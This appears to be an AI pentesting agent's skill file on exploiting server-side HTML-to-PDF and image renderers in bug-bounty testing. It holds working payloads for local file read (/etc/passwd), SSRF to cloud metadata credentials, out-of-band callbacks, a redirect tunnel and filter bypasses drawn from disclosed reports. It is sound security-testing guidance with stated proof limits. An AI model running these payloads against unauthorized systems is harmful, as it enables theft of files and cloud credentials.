---
name: server_side_rendering
description: Injection into server-side HTML renderers — PDF/image/export generators (wkhtmltopdf, headless Chrome, PhantomJS, WeasyPrint, Prince, DomPDF) turned into SSRF, local file read and cloud-metadata theft
---

# Server-Side HTML Rendering (PDF/Image Generators)

When the server renders HTML you influence — invoices, reports, tickets,
resumes, certificates, "export to PDF", link previews, screenshots, OG images —
the renderer is a browser running **inside their network**. HTML injection there
is not cosmetic: it is SSRF, file read and sometimes code execution.

## Attack surface

- Export/download buttons producing PDF/PNG/DOCX: invoices, statements, reports, receipts, tickets, résumé builders, e-signature documents, analytics exports.
- Fields that end up in the document: names, addresses, company name, notes, line items, custom templates, uploaded HTML/Markdown/SVG, URL-to-PDF features.
- Screenshot/preview services ("generate thumbnail of this URL").

## Detection — probe and signal

Inject into each field that appears in the rendered output, generate the
document, and **open the result** (PNG/JPEG output: `view_image`). There is no `pdftotext` in the sandbox:
open the PDF URL in the browser tool and screenshot it, or pull the text and
any embedded attachment out of the streams in Python:

```python
import re, sys, zlib
raw = open(sys.argv[1], "rb").read()
for m in re.finditer(rb"stream\r?\n(.*?)\r?\nendstream", raw, re.S):
    try: data = zlib.decompress(m.group(1))
    except zlib.error: data = m.group(1)
    if re.search(rb"bz1|root:|BAZ|JS:", data): print(data[:2000])
```

(Text in a PDF is often split into `(b) Tj (z1) Tj` runs: search for short
markers, or render in the browser when the grep finds nothing.)

| Step | Payload | Signal |
|---|---|---|
| 1. HTML rendered? | `<b>bz1</b><i>bz2</i>` | bold/italic text in the PDF rather than literal tags |
| 2. Fetches resources? | `<img src="https://<interactsh-host>/img">`, `<link rel=stylesheet href=...>` | callback from the target's IP; `User-Agent` names the engine (`wkhtmltopdf`, `HeadlessChrome`, `WeasyPrint`, `PhantomJS`, `Prince`) |
| 3. Runs JavaScript? | `<script>document.write('JS:'+navigator.userAgent+':'+location.href)</script>` | text appears — engine executes JS; `location.href` shows `file://` or internal URL |
| 4. Local files | `<iframe src="file:///etc/passwd" width=800 height=800>`, `<embed src=...>`, `<object data=...>`, `<link rel=attachment href="file:///etc/passwd">` (WeasyPrint attaches it to the PDF) | file content in the document or as a PDF attachment |
| 4b. JS file read | `<script>x=new XMLHttpRequest();x.onload=function(){document.write(this.responseText)};x.open("GET","file:///etc/passwd");x.send();</script>` | content written |
| 5. Internal SSRF | `<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">`, `http://localhost:port/`, internal hostnames | metadata/internal page rendered → see `ssrf`, `cloud/aws` |
| 6. Redirect trick | point `<img>`/`<iframe>` at a server that 302s to `file://` or `http://169.254.169.254/` | bypasses scheme filters on the input. Needs a public server you control (interactsh cannot redirect): run a tiny redirect server in the sandbox and expose it with `cloudflared tunnel --url http://localhost:8088` (prints a public `https://*.trycloudflare.com` URL) |

Engine notes:

| Engine | Notes |
|---|---|
| wkhtmltopdf (old Qt WebKit) | JS on by default, `file://` readable unless `--disable-local-file-access`; very common in PHP/Ruby/Python stacks (`snappy`, `wicked_pdf`, `pdfkit`) |
| Headless Chrome / Puppeteer / Playwright | JS on; `file://` blocked from http origins, but readable if the page itself is loaded from `file://` or with `--allow-file-access-from-files`; DevTools port exposure; SSRF always |
| PhantomJS | old WebKit, JS on, `file://` usually readable |
| WeasyPrint | no JS; `<link rel=attachment>` and `url()` fetches give SSRF and file embedding |
| DomPDF (PHP) | no JS by default; `isRemoteEnabled` SSRF; old versions RCE via font cache (CVE-2022-28368) |
| Prince / iText / Flying Saucer | resource fetches → SSRF; XXE in XHTML inputs (`xxe`) |
| LaTeX-based | `\input{/etc/passwd}`, `\write18` — `search_payload_reference(query="latex", topic="latex_injection")` |

When markup is escaped, try contexts the template doesn't escape: CSS fields
(`background:url(http://...)`), SVG uploads, Markdown, filenames, and HTML
attributes (`" onerror=...`). Reference:
`search_payload_reference(query="pdf generator ssrf")`.

## Real-world patterns

`search_disclosed_reports(query="pdf export html injection")`, `query="wkhtmltopdf"`, `query="pdf ssrf"`:

- Visma #809819 — HTML injection in PDF export led to local file read.
- Many invoice/report generators chain this to AWS metadata credentials — search `query="pdf metadata credentials"`.

## Proof standard

- The input request, the generated document (screenshot or extracted text) showing rendered markup, and the escalation evidence: interactsh callback with the engine user-agent, a harmless local file (`/etc/hostname`, `/etc/passwd`), or metadata **role name** (stop before fetching credentials unless the program allows it).
- Note who can trigger generation and whose documents it affects (self-only exports are lower impact unless the renderer reaches internal resources — SSRF impact holds regardless).

## Anti-patterns

- Reporting "HTML injection in PDF" with only bold text rendered and no fetch/file access.
- Pulling real cloud credentials or sensitive files beyond the proof.
- Forgetting cached documents: regenerate after each payload change.

## Tells from disclosed reports

About 10 relevant reports; most are SSRF-class filings about a PDF/screenshot renderer.

- **Beat the tag filter with parser confusion.** Shopify's packing-slip template stripped `<iframe>`, but `<svg><style><h1/><iframe src="https://kubernetes.default.svc/livez?verbose" width=1001 height=1001>` survived and rendered the response in the PDF; only HTTPS targets worked there, so metadata was out but the in-cluster Kubernetes API was reachable (Shopify #1115139). Try the `<svg><style>` prefix, unclosed tags and attribute-context breaks when iframe/script are filtered; check which schemes the renderer allows.
- **Inject through a JSON field stored for the PDF, not only a template editor.** In a DoD checklist tool the `globalInfo.name` value saved by `/api/save/` was echoed into the generated PDF page: `</script><script>document.write('<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>" ...>')</script>` rendered the IAM credentials into the document (#1628209). Semrush's invoice PDF took the billing address unescaped from another service, a trust-boundary slip between two systems (Semrush #2077985, high). Fields set elsewhere (profile, billing, company) are often rendered later in invoices and exports.
- **Markdown to PDF is the same thing.** `markdown-pdf` (PhantomJS) ran `<script>` in markdown and `XMLHttpRequest` to `file:///etc/passwd`, with the contents written into the PDF (#360727). Any "convert my .md/.html to PDF" feature or library is a candidate.
- **A headless-Chrome renderer plus a second internal service gives RCE.** jsreport used Puppeteer for HTML to PDF, allowing `<img>`/auto-submitted `<form>` GET and POST to internal ports; chained with the script-manager's random-port local server it executed code (#660565). Use the renderer to hit localhost-only admin ports with POSTs, not only to read.
- **Screenshot/preview services send secrets.** A Liquid theme `window.location = "https://<oast>/"` made Shopify's screenshot service request your server and expose its internal `X-ABS-App-Token` header (Shopify #1067443). Capture the full headers of the callback, not only the source IP.
- **The export path skips authorization.** HackerOne's `exportReportPdf` assembled timeline content without the per-activity visibility checks, exposing internal team activity and limited-disclosure reports (#3577216). Also compare PDF/CSV export against the on-screen view for the same object.
- **Next.js/SSR route twin.** A gateway rule on `/internal/...` did not apply to `/_next/data/<buildId>/internal/....json`, which Next served to anonymous callers (Shopify #3954327); read the `buildId` from `/login` at run time and compare against a route that does check its own session, or the 404/302 control confuses a retest. Cached SSR pages that embed `Set-Cookie` or session tokens in the HTML are cache-deception targets (Abritel #1698316, `.jpeg` suffix on a search URL, high).
